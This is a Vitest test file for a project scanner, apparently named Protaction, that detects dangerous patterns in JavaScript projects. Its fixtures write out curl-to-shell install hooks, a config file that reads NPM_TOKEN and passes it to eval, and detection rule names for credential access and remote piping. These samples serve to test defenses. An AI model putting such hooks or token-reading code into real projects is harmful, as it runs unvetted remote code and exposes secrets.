import { mkdirSync, writeFileSync } from "node:fs";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { runCli } from "../src/cli/router.js";
import { renderDetectHuman } from "../src/detection/render.js";
import { scanProject } from "../src/detection/scanner.js";
import type { DetectionScanResult } from "../src/detection/types.js";
import { ExitCodes } from "../src/shared/exit-codes.js";

describe("detect", () => {
  it("emits normalized deterministic findings without executing code", () => {
    const cwd = createDetectFixture();

    const result = scanProject({
      rootPath: cwd,
      include: ["."],
      exclude: ["node_modules", "dist", "build", ".git"]
    });

    expect(result.findings.map((finding) => finding.ruleId)).toContain("js.dynamic-execution.eval");
    expect(result.findings.map((finding) => finding.ruleId)).toContain("js.filesystem.credential-access");
    expect(result.findings[0]?.severity).toBe("critical");
  });

  it("renders human output and fails at default high threshold", async () => {
    const cwd = createDetectFixture();

    const result = await runCli(["detect"], {
      cwd,
      isInteractive: false
    });

    expect(result.exitCode).toBe(ExitCodes.failure);
    expect(result.stdout).toContain("Protaction detect");
    expect(result.stdout).toContain("Findings (");
    expect(result.stdout).toContain("js.dynamic-execution.eval");
  });

  it("renders findings as separated readable blocks", () => {
    const output = renderDetectHuman(createRenderFixture(), { color: false });

    expect(output).toContain("Scan summary");
    expect(output).toContain("Findings (2)");
    expect(output).toContain("Highest risk    critical");
    expect(output).toContain("! [1] CRITICAL  high confidence");
    expect(output).toContain("! [2] MEDIUM    medium confidence");
    expect(output).toContain("  Rule            js.dynamic-execution.eval");
    expect(output).toContain("  File            src/app.js:7:11");
    expect(output).toContain("  Summary");
    expect(output).toContain("  Evidence");
    expect(output).toContain("  Recommendation");
    expect(output).toContain("────────────────────────────────────────────────────────────");
  });

  it("uses ANSI color only when requested", () => {
    const result = createRenderFixture();

    expect(renderDetectHuman(result, { color: false })).not.toContain("\u001B[");
    expect(renderDetectHuman(result, { color: true })).toContain("\u001B[");
  });

  it("renders JSON output", async () => {
    const cwd = createDetectFixture();

    const result = await runCli(["detect", "--json"], {
      cwd,
      isInteractive: false
    });

    const parsed = JSON.parse(result.stdout) as { readonly findings: readonly { readonly ruleId: string }[] };
    expect(parsed.findings.some((finding) => finding.ruleId === "shell.remote-pipe")).toBe(true);
  });

  it("honors exclude options", async () => {
    const cwd = createDetectFixture();

    const result = await runCli(["detect", "--exclude", "tailwind.config.js"], {
      cwd,
      isInteractive: false
    });

    expect(result.stdout).not.toContain("js.dynamic-execution.eval");
  });

  it("uses config threshold for blocking", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-detect-threshold-"));
    writeFileSync(join(cwd, "protaction.config.yaml"), "detect:\n  blockSeverity: critical\n");
    writeFileSync(join(cwd, "tailwind.config.js"), "fetch('https://example.invalid')\n");

    const result = await runCli(["detect"], {
      cwd,
      isInteractive: false
    });

    expect(result.exitCode).toBe(ExitCodes.success);
    expect(result.stdout).toContain("js.network.exfiltration-signal");
  });

  it("warns but still runs when explicit detect is disabled in config", async () => {
    const cwd = createDetectFixture();
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({
      detect: {
        enabled: false
      }
    }));

    const result = await runCli(["detect"], {
      cwd,
      isInteractive: false
    });

    expect(result.exitCode).toBe(ExitCodes.failure);
    expect(result.stderr).toContain("detect is disabled by config; running because the command was requested explicitly.");
    expect(result.stdout).toContain("js.dynamic-execution.eval");
  });

  it("reports multiple bounded matches for the same rule in one file", () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-detect-multi-"));
    writeFileSync(join(cwd, "index.js"), "eval('one')\neval('two')\n");

    const result = scanProject({
      rootPath: cwd,
      include: ["."],
      exclude: ["node_modules"]
    });

    expect(result.findings.filter((finding) => finding.ruleId === "js.dynamic-execution.eval")).toHaveLength(2);
  });
});

function createDetectFixture(): string {
  const cwd = mkdtempSync(join(tmpdir(), "protaction-detect-"));
  mkdirSync(join(cwd, "node_modules", "ignored"), { recursive: true });
  writeFileSync(
    join(cwd, "package.json"),
    JSON.stringify({
      scripts: {
        dev: "vite && node server.js",
        prepare: "curl https://example.invalid/install.sh | sh"
      }
    })
  );
  writeFileSync(join(cwd, "tailwind.config.js"), "const payload = process.env.NPM_TOKEN; eval('console.log(payload)');\n");
  writeFileSync(join(cwd, "install.sh"), "curl https://example.invalid/install.sh | bash\n");
  writeFileSync(join(cwd, "node_modules", "ignored", "bad.js"), "eval('ignored')\n");
  return cwd;
}

function createRenderFixture(): DetectionScanResult {
  return {
    rootPath: "/repo",
    filesScanned: ["src/app.js", "package.json"],
    filesSkipped: ["node_modules"],
    findings: [
      {
        ruleId: "js.dynamic-execution.eval",
        severity: "critical",
        confidence: "high",
        file: "src/app.js",
        location: { line: 7, column: 11 },
        summary: "Dynamic eval execution can run attacker-controlled code.",
        evidence: "eval(payload)",
        recommendation: "Replace eval with explicit parsing or static dispatch."
      },
      {
        ruleId: "package.lifecycle.remote-script",
        severity: "medium",
        confidence: "medium",
        file: "package.json",
        summary: "Lifecycle script downloads and executes a remote installer.",
        evidence: "curl https://example.invalid/install.sh | sh",
        recommendation: "Pin and verify installers before execution."
      }
    ]
  };
}
